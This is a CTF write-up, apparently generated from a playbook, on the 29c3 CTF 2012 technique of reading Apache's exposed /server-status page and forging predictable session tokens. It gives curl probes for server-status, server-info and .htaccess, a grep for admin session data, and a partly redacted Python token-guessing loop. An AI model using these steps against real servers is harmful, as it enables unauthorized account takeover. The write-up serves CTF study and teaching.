# CTF Web - Auth & Access Control Attacks - Apache mod status Information Disclosure + Session Forging (29c3 CTF 2012)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5F073487A3671AE3`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#apache-mod-status-information-disclosure-session-forging-29c3-ctf-2012
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Apache's mod_status endpoint (/server-status) is left enabled and accessible, leaking active request URLs, client IP addresses, and request parameters. Combined with session pattern analysis, this enables session forging to impersonate authenticated users.

## Concept

Apply the documented Apache mod status Information Disclosure + Session Forging (29c3 CTF 2012) technique when a challenge shows the same pattern.

## Objective

Apply the documented Apache mod status Information Disclosure + Session Forging (29c3 CTF 2012) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Apache's mod_status endpoint (/server-status) is left enabled and accessible, leaking active request URLs, client IP addresses, and request parameters. Combined with session patter
- Apache mod status Information Disclosure + Session Forging (29c3 CTF 2012)

## Tools

nikto, curl, python

## Phases

### analysis: Recognize Apache mod status Information Disclosure + Session Forging (29c3 CTF 2012)

Apache's mod_status endpoint (/server-status) is left enabled and accessible, leaking active request URLs, client IP addresses, and request parameters. Combined with session pattern analysis, this enables session forging to impersonate authenticated users.

### exploitation: Apache mod status Information Disclosure + Session Forging (29c3 CTF 2012)

Apply the documented apache mod status information disclosure + session forging (29c3 ctf 2012) technique with challenge-specific parameters and inspect the result.

```bash
# Check if mod_status is enabled
curl http://target/server-status
curl http://target/server-status?auto   # machine-readable format

# Also try common info-leak endpoints
curl http://target/server-info          # mod_info (Apache config details)
curl http://target/.htaccess            # sometimes readable
```

### analysis: Apache mod status Information Disclosure + Session Forging (29c3 CTF 2012) (implementation 2)

Apply the documented apache mod status information disclosure + session forging (29c3 ctf 2012) technique with challenge-specific parameters and inspect the result.

```bash
# Extract admin session info from server-status
curl -s http://target/server-status | grep -i 'admin\|session\|cookie'

# If session tokens follow a predictable pattern (e.g., md5(username+ip+timestamp)):
python3 -c "
import hashlib, time
admin_ip = '{target_ip}'  # observed from server-status
ts = int(time.time())
for offset in range(-10, 10):
    token = <REDACTED_SECRET>
    print(token)
"
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#apache-mod-status-information-disclosure-session-forging-29c3-ctf-2012

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
